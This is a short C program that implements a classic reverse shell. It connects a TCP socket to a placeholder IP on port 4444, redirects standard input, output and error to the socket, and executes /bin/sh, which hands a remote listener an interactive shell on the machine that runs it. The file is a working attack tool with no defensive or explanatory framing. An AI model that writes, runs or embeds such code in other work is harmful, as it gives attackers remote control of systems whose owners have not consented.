#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>

void reverse_shell(const char *ip, int port) {
    int sock = 0;
    struct sockaddr_in serv_addr;

    if ((sock = socket(AF_INET, SOCK_STREAM, 0)) < 0) {
        printf("\n Socket creation error \n");
        return;
    }

    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(port);

    if (inet_pton(AF_INET, ip, &serv_addr.sin_addr) <= 0) {
        printf("\n Invalid address/ Address not supported \n");
        return;
    }

    if (connect(sock, (struct sockaddr *)&serv_addr, sizeof(serv_addr)) < 0) {
        printf("\n Connection Failed \n");
        return;
    }

    dup2(sock, 0);
    dup2(sock, 1);
    dup2(sock, 2);

    char *const argv[] = {"/bin/sh", NULL};
    execve("/bin/sh", argv, NULL);
}

int main() {
    reverse_shell("your_local_ip", 4444);
    return 0;
}
